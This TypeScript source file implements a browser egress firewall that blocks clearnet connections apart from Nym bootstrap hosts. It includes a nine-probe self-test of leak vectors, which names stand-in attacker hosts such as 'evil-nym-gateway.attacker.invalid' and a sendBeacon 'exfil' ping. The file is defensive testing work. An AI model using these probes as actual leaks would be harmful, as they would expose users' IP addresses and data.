export type EgressVector =
  | 'fetch'
  | 'xhr'
  | 'websocket'
  | 'sendBeacon'
  | 'eventSource'
  | 'webrtc'
  | 'webtransport'
  | 'worker';

export interface FirewallEvent {
  id: number;
  timestamp: number;
  vector: EgressVector;
  target: string;
  action: 'BLOCKED' | 'ALLOWED_NYM_EXCEPTION' | 'ALLOWED_SAME_ORIGIN';
  reason: string;
  stackPreview?: string;
}

export interface FirewallPolicy {
  /**
   * Documented Nym clearnet bootstrap exceptions (per Nym Routing Report spec):
   * 1. https://validator.nymtech.net/api/v1/* (default TLS port 443 — topology & IPR discovery)
   * 2. wss://<registered-nym-entry-gateway>:9000|9001 (ONLY hostnames/IPs present in allowedNymGatewayHosts!)
   */
  allowNymBootstrapExceptions: boolean;
  /** Allow exact same-origin (protocol + hostname + port) UI assets & Next.js routes. */
  allowSameOrigin: boolean;
  /** Live set of registered Nym Entry Gateway hostnames/IPs populated from validator.nymtech.net. */
  allowedNymGatewayHosts?: string[];
  /** Optional explicit host allowlist (empty by default). */
  extraAllowedHosts?: string[];
  onEvent?: (ev: FirewallEvent) => void;
}

export interface RedTeamProbeResult {
  vector: EgressVector;
  attackName: string;
  target: string;
  blocked: boolean;
  detail: string;
}

const NYM_TOPOLOGY_HOST = 'validator.nymtech.net';

interface ParsedTarget {
  valid: boolean;
  origin: string;
  host: string;
  protocol: string;
  port: string;
  pathname: string;
}

function parseTargetUrl(raw: string): ParsedTarget {
  try {
    const base = typeof globalThis.location !== 'undefined' ? globalThis.location.origin : 'https://localhost';
    const u = new URL(raw, base);
    return {
      valid: true,
      origin: u.origin.toLowerCase(),
      host: u.hostname.toLowerCase().replace(/^\[|\]$/g, ''),
      protocol: u.protocol.toLowerCase(),
      port: u.port,
      pathname: u.pathname,
    };
  } catch {
    return { valid: false, origin: '', host: '', protocol: '', port: '', pathname: '' };
  }
}

/**
 * Audit Fix #1 & #3:
 * Strictly validates Nym clearnet bootstrap exceptions:
 *  - Exception #1: HTTPS on default port 443 to validator.nymtech.net/api/v1/* ONLY.
 *  - Exception #2: WSS on port 9000/9001 ONLY to hostnames/IPs explicitly synced from
 *    Nym's live validator directory (`allowedNymGatewayHosts`). Blocks Trojan subdomain
 *    spoofing like `wss://evil-gateway.attacker.com:9001/`.
 */
export function isNymBootstrapException(
  vector: EgressVector,
  target: string,
  allowedNymGatewayHosts?: ReadonlySet<string>
): { allowed: boolean; reason: string } {
  const parsed = parseTargetUrl(target);
  if (!parsed.valid) {
    return { allowed: false, reason: 'Malformed URL rejected (fail-closed)' };
  }

  // Exception #1: Nym topology discovery
  if (
    (vector === 'fetch' || vector === 'xhr') &&
    parsed.protocol === 'https:' &&
    parsed.host === NYM_TOPOLOGY_HOST &&
    (parsed.port === '' || parsed.port === '443') &&
    parsed.pathname.startsWith('/api/v1/')
  ) {
    return {
      allowed: true,
      reason: 'Nym documented clearnet exception #1: validator.nymtech.net/api/v1/* topology discovery',
    };
  }

  // Exception #2: Verified Nym Entry Gateway WebSocket ONLY (TLS wss: ONLY — plaintext ws: blocked!)
  if (vector === 'websocket' && parsed.protocol === 'wss:') {
    const isValidPort = parsed.port === '9000' || parsed.port === '9001';
    if (isValidPort && allowedNymGatewayHosts && allowedNymGatewayHosts.has(parsed.host)) {
      return {
        allowed: true,
        reason: `Nym documented clearnet exception #2: topology-verified TLS Nym Entry Gateway (${parsed.host}:${parsed.port})`,
      };
    }
    return {
      allowed: false,
      reason: `Blocked unverified WebSocket host (${parsed.host}:${parsed.port || 'default'}) — not in live bonded Nym entry gateway directory`,
    };
  }
  if (vector === 'websocket' && parsed.protocol === 'ws:') {
    return {
      allowed: false,
      reason: `Blocked plaintext ws:// WebSocket (${parsed.host}) — TLS wss:// mandatory`,
    };
  }

  return { allowed: false, reason: 'Unauthorized clearnet egress attempt' };
}

/**
 * 9-Vector Fail-Closed Browser Egress Firewall (Audit-Hardened v2.3).
 * Hard-blocks unauthorized clearnet leaks across:
 *   1. window.fetch (native Request.prototype.url getter immune to own-property shadowing)
 *   2. XMLHttpRequest.prototype.open
 *   3. window.WebSocket (strictly pinned to topology-verified Nym entry gateways!)
 *   4. Navigator.prototype.sendBeacon
 *   5. window.EventSource
 *   6. window.RTCPeerConnection (blocks WebRTC STUN/ICE real-IP leakage!)
 *   7. window.WebTransport
 *   8. window.SharedWorker & non-blob Worker
 *   9. HTMLIFrameElement / Document.prototype.createElement('iframe') fresh-realm escape lock
 */
export class GhostWireEgressFirewall {
  private active = false;
  private seq = 0;
  private events: FirewallEvent[] = [];
  private policy: FirewallPolicy;
  private allowedNymGateways: Set<string>;

  private origFetch?: typeof globalThis.fetch;
  private origRequestUrlGet?: () => string;
  private origXhrOpen?: typeof XMLHttpRequest.prototype.open;
  private origWebSocket?: typeof WebSocket;
  private origSendBeacon?: typeof Navigator.prototype.sendBeacon;
  private origEventSource?: typeof EventSource;
  private origRTCPeerConnection?: typeof RTCPeerConnection;
  private origWebkitRTCPeerConnection?: typeof RTCPeerConnection;
  private origWebTransport?: unknown;
  private origSharedWorker?: unknown;
  private origWorker?: unknown;
  private origCreateElement?: typeof Document.prototype.createElement;
  private origCreateElementNS?: typeof Document.prototype.createElementNS;
  private origIframeCWDesc?: PropertyDescriptor;
  private origIframeCDDesc?: PropertyDescriptor;

  constructor(policy: Partial<FirewallPolicy> = {}) {
    this.policy = {
      allowNymBootstrapExceptions: policy.allowNymBootstrapExceptions ?? true,
      allowSameOrigin: policy.allowSameOrigin ?? true,
      allowedNymGatewayHosts: policy.allowedNymGatewayHosts ?? [],
      extraAllowedHosts: policy.extraAllowedHosts ?? [],
      onEvent: policy.onEvent,
    };
    this.allowedNymGateways = new Set(
      (this.policy.allowedNymGatewayHosts ?? []).map((h) => h.toLowerCase())
    );
  }

  /**
   * Registers verified Nym Entry Gateway hostnames/IPs fetched from `validator.nymtech.net`.
   */
  public syncNymEntryGateways(hosts: string[]): number {
    for (const h of hosts) {
      const clean = h.trim().toLowerCase();
      if (clean) this.allowedNymGateways.add(clean);
    }
    return this.allowedNymGateways.size;
  }

  public getAllowedGatewayCount(): number {
    return this.allowedNymGateways.size;
  }

  public isActive(): boolean {
    return this.active;
  }

  public getEvents(): FirewallEvent[] {
    return [...this.events];
  }

  public getBlockedCount(): number {
    return this.events.filter((e) => e.action === 'BLOCKED').length;
  }

  public clearEvents(): void {
    this.events = [];
  }

  private record(vector: EgressVector, target: string, action: FirewallEvent['action'], reason: string): FirewallEvent {
    const stack = new Error().stack?.split('\n').slice(2, 5).join(' | ');
    const ev: FirewallEvent = {
      id: ++this.seq,
      timestamp: Date.now(),
      vector,
      target,
      action,
      reason,
      stackPreview: stack,
    };
    this.events.push(ev);
    if (this.events.length > 200) this.events.shift();
    this.policy.onEvent?.(ev);
    return ev;
  }

  private evaluate(vector: EgressVector, target: string): { allowed: boolean; reason: string; action: FirewallEvent['action'] } {
    if (vector === 'webrtc') {
      return {
        allowed: false,
        action: 'BLOCKED',
        reason: 'WebRTC RTCPeerConnection blocked (prevents STUN/ICE clearnet IP leak)',
      };
    }

    if (vector === 'webtransport') {
      return {
        allowed: false,
        action: 'BLOCKED',
        reason: 'WebTransport HTTP/3 QUIC egress blocked (prevents clearnet QUIC bypass)',
      };
    }

    if (vector === 'worker') {
      if (target.startsWith('blob:')) {
        return { allowed: true, action: 'ALLOWED_SAME_ORIGIN', reason: 'In-memory blob: Worker URL (smolmix-wasm)' };
      }
      return {
        allowed: false,
        action: 'BLOCKED',
        reason: `Blocked external/data/SharedWorker clearnet escape (${target})`,
      };
    }

    if (target.startsWith('blob:') || target.startsWith('data:')) {
      return { allowed: true, action: 'ALLOWED_SAME_ORIGIN', reason: 'In-memory blob/data URL (WASM worker)' };
    }

    const parsed = parseTargetUrl(target);
    if (!parsed.valid) {
      return { allowed: false, action: 'BLOCKED', reason: `Malformed egress URL blocked (${target})` };
    }

    // Audit Fix #3: Strict exact origin match (protocol + hostname + port — prevents HTTP downgrade!)
    if (this.policy.allowSameOrigin && typeof globalThis.location !== 'undefined') {
      if (parsed.origin === globalThis.location.origin.toLowerCase()) {
        return {
          allowed: true,
          action: 'ALLOWED_SAME_ORIGIN',
          reason: 'Strict same-origin app asset / local UI route',
        };
      }
    }

    if (this.policy.extraAllowedHosts?.map((h) => h.toLowerCase()).includes(parsed.host)) {
      return {
        allowed: true,
        action: 'ALLOWED_NYM_EXCEPTION',
        reason: `Explicitly allowlisted host (${parsed.host})`,
      };
    }

    if (this.policy.allowNymBootstrapExceptions) {
      const ex = isNymBootstrapException(vector, target, this.allowedNymGateways);
      if (ex.allowed) {
        return { allowed: true, action: 'ALLOWED_NYM_EXCEPTION', reason: ex.reason };
      }
      if (vector === 'websocket') {
        return { allowed: false, action: 'BLOCKED', reason: ex.reason };
      }
    }

    return {
      allowed: false,
      action: 'BLOCKED',
      reason: `Fail-closed firewall blocked clearnet ${vector} egress to ${target}`,
    };
  }

  public install(): void {
    if (this.active) return;
    const g = globalThis as Record<string, unknown>;
    const self = this;

    if (typeof globalThis.fetch === 'function') {
      this.origFetch = globalThis.fetch.bind(globalThis);
      this.origRequestUrlGet =
        typeof Request !== 'undefined'
          ? (Object.getOwnPropertyDescriptor(Request.prototype, 'url')?.get as (() => string) | undefined)
          : undefined;
      globalThis.fetch = (input: RequestInfo | URL, init?: RequestInit): Promise<Response> => {
        const isReq = typeof Request !== 'undefined' && input instanceof Request;
        // Round-4 HIGH-2 + Round-6 HIGH-3 FIX: Native Request.prototype.url getter + force `redirect: 'error'`
        const url = isReq
          ? self.origRequestUrlGet
            ? self.origRequestUrlGet.call(input)
            : input.url
          : String(input);
        const verdict = self.evaluate('fetch', url);
        self.record('fetch', url, verdict.action, verdict.reason);
        if (!verdict.allowed) {
          return Promise.reject(new Error(`[GhostWire Firewall] ${verdict.reason}`));
        }
        const safeInit: RequestInit = { ...init, redirect: 'error' };
        return self.origFetch!(isReq ? input : url, safeInit);
      };
    }

    if (typeof XMLHttpRequest !== 'undefined' && XMLHttpRequest.prototype?.open) {
      this.origXhrOpen = XMLHttpRequest.prototype.open;
      XMLHttpRequest.prototype.open = function (
        this: XMLHttpRequest,
        method: string,
        url: string | URL,
        async?: boolean,
        username?: string | null,
        password?: string | null
      ) {
        const target = typeof url === 'string' ? url : url.toString();
        const verdict = self.evaluate('xhr', target);
        self.record('xhr', target, verdict.action, verdict.reason);
        if (!verdict.allowed) {
          throw new Error(`[GhostWire Firewall] ${verdict.reason}`);
        }
        // Round-2 HIGH-3 FIX: Pass stringified `target` (never re-evaluate `url.toString()`!)
        return self.origXhrOpen!.call(this, method, target, async ?? true, username ?? null, password ?? null);
      } as typeof XMLHttpRequest.prototype.open;
    }

    if (typeof WebSocket !== 'undefined') {
      this.origWebSocket = WebSocket;
      const OrigWS = this.origWebSocket;
      const GuardedWebSocket = function (this: unknown, url: string | URL, protocols?: string | string[]) {
        const target = typeof url === 'string' ? url : url.toString();
        const verdict = self.evaluate('websocket', target);
        self.record('websocket', target, verdict.action, verdict.reason);
        if (!verdict.allowed) {
          throw new Error(`[GhostWire Firewall] ${verdict.reason}`);
        }
        return protocols !== undefined ? new OrigWS(target, protocols) : new OrigWS(target);
      } as unknown as typeof WebSocket;
      GuardedWebSocket.prototype = OrigWS.prototype;
      Object.assign(GuardedWebSocket, {
        CONNECTING: OrigWS.CONNECTING,
        OPEN: OrigWS.OPEN,
        CLOSING: OrigWS.CLOSING,
        CLOSED: OrigWS.CLOSED,
      });
      g.WebSocket = GuardedWebSocket;
    }

    if (typeof Navigator !== 'undefined' && typeof Navigator.prototype?.sendBeacon === 'function') {
      this.origSendBeacon = Navigator.prototype.sendBeacon;
      Navigator.prototype.sendBeacon = function (this: Navigator, url: string | URL, data?: BodyInit | null): boolean {
        const target = typeof url === 'string' ? url : String(url);
        const verdict = self.evaluate('sendBeacon', target);
        self.record('sendBeacon', target, verdict.action, verdict.reason);
        if (!verdict.allowed) {
          throw new Error(`[GhostWire Firewall] ${verdict.reason}`);
        }
        return self.origSendBeacon!.call(this, target, data);
      };
    } else if (typeof navigator !== 'undefined' && typeof navigator.sendBeacon === 'function') {
      this.origSendBeacon = navigator.sendBeacon.bind(navigator);
      navigator.sendBeacon = (url: string | URL, data?: BodyInit | null): boolean => {
        const target = typeof url === 'string' ? url : String(url);
        const verdict = self.evaluate('sendBeacon', target);
        self.record('sendBeacon', target, verdict.action, verdict.reason);
        if (!verdict.allowed) {
          throw new Error(`[GhostWire Firewall] ${verdict.reason}`);
        }
        return self.origSendBeacon!(target, data);
      };
    }

    if (typeof EventSource !== 'undefined') {
      this.origEventSource = EventSource;
      const OrigES = this.origEventSource;
      const GuardedEventSource = function (this: unknown, url: string | URL, init?: EventSourceInit) {
        const target = typeof url === 'string' ? url : url.toString();
        const verdict = self.evaluate('eventSource', target);
        self.record('eventSource', target, verdict.action, verdict.reason);
        if (!verdict.allowed) {
          throw new Error(`[GhostWire Firewall] ${verdict.reason}`);
        }
        return new OrigES(target, init);
      } as unknown as typeof EventSource;
      GuardedEventSource.prototype = OrigES.prototype;
      g.EventSource = GuardedEventSource;
    }

    if (typeof RTCPeerConnection !== 'undefined') {
      this.origRTCPeerConnection = RTCPeerConnection;
      const GuardedRTC = function (config?: RTCConfiguration) {
        const target = JSON.stringify(config?.iceServers ?? [{ urls: 'stun:default' }]);
        const verdict = self.evaluate('webrtc', target);
        self.record('webrtc', target, verdict.action, verdict.reason);
        throw new Error(`[GhostWire Firewall] ${verdict.reason}`);
      } as unknown as typeof RTCPeerConnection;
      g.RTCPeerConnection = GuardedRTC;
      if (typeof g.webkitRTCPeerConnection !== 'undefined') {
        this.origWebkitRTCPeerConnection = g.webkitRTCPeerConnection as typeof RTCPeerConnection;
        g.webkitRTCPeerConnection = GuardedRTC;
      }
    }

    if (typeof g.WebTransport !== 'undefined') {
      this.origWebTransport = g.WebTransport;
      const GuardedWT = function (url: string | URL) {
        const target = typeof url === 'string' ? url : url.toString();
        const verdict = self.evaluate('webtransport', target);
        self.record('webtransport', target, verdict.action, verdict.reason);
        throw new Error(`[GhostWire Firewall] ${verdict.reason}`);
      };
      g.WebTransport = GuardedWT;
    }

    if (typeof g.SharedWorker !== 'undefined') {
      this.origSharedWorker = g.SharedWorker;
      const GuardedSW = function (url: string | URL) {
        const target = typeof url === 'string' ? url : String(url);
        self.record('worker', target, 'BLOCKED', `SharedWorker unconditionally blocked (${target})`);
        throw new Error(`[GhostWire Firewall] SharedWorker unconditionally blocked (${target})`);
      };
      g.SharedWorker = GuardedSW;
    }

    if (typeof g.Worker !== 'undefined') {
      this.origWorker = g.Worker;
      const OrigW = this.origWorker as new (url: string, opts?: unknown) => unknown;
      const GuardedW = function (url: string | URL, opts?: unknown) {
        const target = typeof url === 'string' ? url : url.toString();
        const verdict = self.evaluate('worker', target);
        self.record('worker', target, verdict.action, verdict.reason);
        if (!verdict.allowed) {
          throw new Error(`[GhostWire Firewall] ${verdict.reason}`);
        }
        return new OrigW(target, opts);
      };
      GuardedW.prototype = OrigW.prototype;
      g.Worker = GuardedW;
    }

    // Round-4 HIGH-3 + Round-6 CRIT-2 FIX: Block both createElement('iframe') AND createElementNS(..., 'iframe')
    if (typeof Document !== 'undefined' && typeof Document.prototype?.createElement === 'function') {
      this.origCreateElement = Document.prototype.createElement;
      Document.prototype.createElement = function (this: Document, tagName: string, options?: ElementCreationOptions) {
        if (String(tagName).toLowerCase() === 'iframe') {
          self.record('webrtc', 'document.createElement(iframe)', 'BLOCKED', 'Blocked iframe creation to prevent window.frames unpatched realm escape');
          throw new Error('[GhostWire Firewall] Blocked iframe creation (prevents unpatched window.frames WebRTC/WS escape)');
        }
        return self.origCreateElement!.call(this, tagName, options);
      } as typeof Document.prototype.createElement;
    }
    if (typeof Document !== 'undefined' && typeof Document.prototype?.createElementNS === 'function') {
      this.origCreateElementNS = Document.prototype.createElementNS;
      Document.prototype.createElementNS = function (this: Document, ns: string | null, qualifiedName: string, options?: ElementCreationOptions) {
        if (String(qualifiedName).toLowerCase().endsWith('iframe')) {
          self.record('webrtc', 'document.createElementNS(iframe)', 'BLOCKED', 'Blocked namespaced iframe creation to prevent window.frames escape');
          throw new Error('[GhostWire Firewall] Blocked namespaced iframe creation');
        }
        return self.origCreateElementNS!.call(this, ns, qualifiedName, options);
      } as typeof Document.prototype.createElementNS;
    }
    if (typeof HTMLIFrameElement !== 'undefined' && HTMLIFrameElement.prototype) {
      this.origIframeCWDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentWindow');
      this.origIframeCDDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentDocument');
      try {
        Object.defineProperty(HTMLIFrameElement.prototype, 'contentWindow', {
          configurable: true,
          get() {
            self.record('webrtc', 'about:blank#iframe.contentWindow', 'BLOCKED', 'Blocked iframe fresh-realm escape');
            return null;
          },
        });
        Object.defineProperty(HTMLIFrameElement.prototype, 'contentDocument', {
          configurable: true,
          get() {
            self.record('webrtc', 'about:blank#iframe.contentDocument', 'BLOCKED', 'Blocked iframe fresh-realm document escape');
            return null;
          },
        });
      } catch {}
    }

    this.active = true;
  }

  public uninstall(): void {
    if (!this.active) return;
    const g = globalThis as Record<string, unknown>;
    if (this.origFetch) globalThis.fetch = this.origFetch;
    if (this.origXhrOpen && typeof XMLHttpRequest !== 'undefined') {
      XMLHttpRequest.prototype.open = this.origXhrOpen;
    }
    if (this.origWebSocket) g.WebSocket = this.origWebSocket;
    if (this.origSendBeacon) {
      if (typeof Navigator !== 'undefined' && Navigator.prototype) {
        Navigator.prototype.sendBeacon = this.origSendBeacon;
      } else if (typeof navigator !== 'undefined') {
        navigator.sendBeacon = this.origSendBeacon;
      }
    }
    if (this.origEventSource) g.EventSource = this.origEventSource;
    if (this.origRTCPeerConnection) g.RTCPeerConnection = this.origRTCPeerConnection;
    if (this.origWebkitRTCPeerConnection) g.webkitRTCPeerConnection = this.origWebkitRTCPeerConnection;
    if (this.origWebTransport) g.WebTransport = this.origWebTransport;
    if (this.origSharedWorker) g.SharedWorker = this.origSharedWorker;
    if (this.origWorker) g.Worker = this.origWorker;
    if (this.origCreateElement && typeof Document !== 'undefined' && Document.prototype) {
      Document.prototype.createElement = this.origCreateElement;
    }
    if (this.origCreateElementNS && typeof Document !== 'undefined' && Document.prototype) {
      Document.prototype.createElementNS = this.origCreateElementNS;
    }
    if (typeof HTMLIFrameElement !== 'undefined' && HTMLIFrameElement.prototype) {
      try {
        if (this.origIframeCWDesc) Object.defineProperty(HTMLIFrameElement.prototype, 'contentWindow', this.origIframeCWDesc);
        if (this.origIframeCDDesc) Object.defineProperty(HTMLIFrameElement.prototype, 'contentDocument', this.origIframeCDDesc);
      } catch {}
    }
    this.active = false;
  }

  /**
   * Executes a live 9-Vector Red-Team Clearnet Leak Penetration Gauntlet
   * (including Trojan Nym Gateway Subdomain Spoofing!).
   */
  public async runRedTeamGauntlet(): Promise<RedTeamProbeResult[]> {
    const results: RedTeamProbeResult[] = [];

    // Probe 1: Direct BSC RPC clearnet fetch bypass
    {
      const target = 'https://bsc-testnet-rpc.publicnode.com';
      try {
        await globalThis.fetch(target, {
          method: 'POST',
          body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_chainId', params: [] }),
        });
        results.push({ vector: 'fetch', attackName: 'Direct Clearnet BSC RPC fetch()', target, blocked: false, detail: 'LEAKED' });
      } catch (e) {
        results.push({ vector: 'fetch', attackName: 'Direct Clearnet BSC RPC fetch()', target, blocked: true, detail: (e as Error).message });
      }
    }

    // Probe 2: XMLHttpRequest telemetry exfiltration
    {
      const target = 'https://api.ipify.org?format=json';
      if (typeof XMLHttpRequest !== 'undefined') {
        try {
          const xhr = new XMLHttpRequest();
          xhr.open('GET', target, true);
          xhr.abort();
          results.push({ vector: 'xhr', attackName: 'XMLHttpRequest Clearnet IP Probe', target, blocked: false, detail: 'LEAKED' });
        } catch (e) {
          results.push({ vector: 'xhr', attackName: 'XMLHttpRequest Clearnet IP Probe', target, blocked: true, detail: (e as Error).message });
        }
      } else {
        const verdict = this.evaluate('xhr', target);
        results.push({ vector: 'xhr', attackName: 'XMLHttpRequest Clearnet IP Probe', target, blocked: !verdict.allowed, detail: verdict.reason });
      }
    }

    // Probe 3: Unauthorized Clearnet WebSocket RPC
    {
      const target = 'wss://bsc-testnet-rpc.publicnode.com';
      if (typeof WebSocket !== 'undefined') {
        try {
          const ws = new WebSocket(target);
          ws.close();
          results.push({ vector: 'websocket', attackName: 'Clearnet BSC WebSocket Bypass', target, blocked: false, detail: 'LEAKED' });
        } catch (e) {
          results.push({ vector: 'websocket', attackName: 'Clearnet BSC WebSocket Bypass', target, blocked: true, detail: (e as Error).message });
        }
      } else {
        const verdict = this.evaluate('websocket', target);
        results.push({ vector: 'websocket', attackName: 'Clearnet BSC WebSocket Bypass', target, blocked: !verdict.allowed, detail: verdict.reason });
      }
    }

    // Probe 4 (Audit Fix #1): Trojan Nym Gateway Subdomain + Port 9001 Spoof!
    {
      const target = 'wss://evil-nym-gateway.attacker.invalid:9001/';
      if (typeof WebSocket !== 'undefined') {
        try {
          const ws = new WebSocket(target);
          ws.close();
          results.push({ vector: 'websocket', attackName: 'Trojan Nym-Gateway Subdomain Spoof (:9001)', target, blocked: false, detail: 'LEAKED' });
        } catch (e) {
          results.push({ vector: 'websocket', attackName: 'Trojan Nym-Gateway Subdomain Spoof (:9001)', target, blocked: true, detail: (e as Error).message });
        }
      } else {
        const verdict = this.evaluate('websocket', target);
        results.push({ vector: 'websocket', attackName: 'Trojan Nym-Gateway Subdomain Spoof (:9001)', target, blocked: !verdict.allowed, detail: verdict.reason });
      }
    }

    // Probe 5: navigator.sendBeacon silent tracking ping
    {
      const target = 'https://telemetry.clearnet-tracker.invalid/ping';
      if (typeof navigator !== 'undefined' && typeof navigator.sendBeacon === 'function') {
        try {
          navigator.sendBeacon(target, 'leak=1');
          results.push({ vector: 'sendBeacon', attackName: 'navigator.sendBeacon Background Exfil', target, blocked: false, detail: 'LEAKED' });
        } catch (e) {
          results.push({ vector: 'sendBeacon', attackName: 'navigator.sendBeacon Background Exfil', target, blocked: true, detail: (e as Error).message });
        }
      } else {
        const verdict = this.evaluate('sendBeacon', target);
        results.push({ vector: 'sendBeacon', attackName: 'navigator.sendBeacon Background Exfil', target, blocked: !verdict.allowed, detail: verdict.reason });
      }
    }

    // Probe 6: EventSource (SSE) clearnet stream
    {
      const target = 'https://stream.clearnet-rpc.invalid/events';
      if (typeof EventSource !== 'undefined') {
        try {
          const es = new EventSource(target);
          es.close();
          results.push({ vector: 'eventSource', attackName: 'EventSource SSE Metadata Stream', target, blocked: false, detail: 'LEAKED' });
        } catch (e) {
          results.push({ vector: 'eventSource', attackName: 'EventSource SSE Metadata Stream', target, blocked: true, detail: (e as Error).message });
        }
      } else {
        const verdict = this.evaluate('eventSource', target);
        results.push({ vector: 'eventSource', attackName: 'EventSource SSE Metadata Stream', target, blocked: !verdict.allowed, detail: verdict.reason });
      }
    }

    // Probe 7: WebRTC STUN Real-IP Leak
    {
      const target = 'stun:stun.l.google.com:19302';
      if (typeof RTCPeerConnection !== 'undefined') {
        try {
          const pc = new RTCPeerConnection({ iceServers: [{ urls: target }] });
          pc.close();
          results.push({ vector: 'webrtc', attackName: 'WebRTC STUN/ICE Clearnet IP Leak', target, blocked: false, detail: 'LEAKED' });
        } catch (e) {
          results.push({ vector: 'webrtc', attackName: 'WebRTC STUN/ICE Clearnet IP Leak', target, blocked: true, detail: (e as Error).message });
        }
      } else {
        const verdict = this.evaluate('webrtc', target);
        results.push({ vector: 'webrtc', attackName: 'WebRTC STUN/ICE Clearnet IP Leak', target, blocked: !verdict.allowed, detail: verdict.reason });
      }
    }

    // Probe 8 (v2.1): Plaintext ws:// downgrade attempt on Nym gateway port 9001 (live WebSocket constructor!)
    {
      const target = 'ws://185.100.86.112:9001/';
      if (typeof WebSocket !== 'undefined') {
        try {
          const ws = new WebSocket(target);
          ws.close();
          results.push({ vector: 'websocket', attackName: 'Plaintext ws:// TLS Downgrade (:9001)', target, blocked: false, detail: 'LEAKED' });
        } catch (e) {
          results.push({ vector: 'websocket', attackName: 'Plaintext ws:// TLS Downgrade (:9001)', target, blocked: true, detail: (e as Error).message });
        }
      } else {
        const verdict = this.evaluate('websocket', target);
        this.record('websocket', target, verdict.action, verdict.reason);
        results.push({ vector: 'websocket', attackName: 'Plaintext ws:// TLS Downgrade (:9001)', target, blocked: !verdict.allowed, detail: verdict.reason });
      }
    }

    // Probe 9 (v2.1): WebTransport QUIC clearnet bypass (live constructor when present + telemetry log!)
    {
      const target = 'https://quic-tracker.clearnet.invalid/';
      const WT = (globalThis as Record<string, unknown>).WebTransport as (new (u: string) => { close?: () => void }) | undefined;
      if (typeof WT === 'function') {
        try {
          const wt = new WT(target);
          wt.close?.();
          results.push({ vector: 'webtransport', attackName: 'WebTransport HTTP/3 QUIC Bypass', target, blocked: false, detail: 'LEAKED' });
        } catch (e) {
          results.push({ vector: 'webtransport', attackName: 'WebTransport HTTP/3 QUIC Bypass', target, blocked: true, detail: (e as Error).message });
        }
      } else {
        const verdict = this.evaluate('webtransport', target);
        this.record('webtransport', target, verdict.action, verdict.reason);
        results.push({ vector: 'webtransport', attackName: 'WebTransport HTTP/3 QUIC Bypass', target, blocked: !verdict.allowed, detail: verdict.reason });
      }
    }

    return results;
  }
}
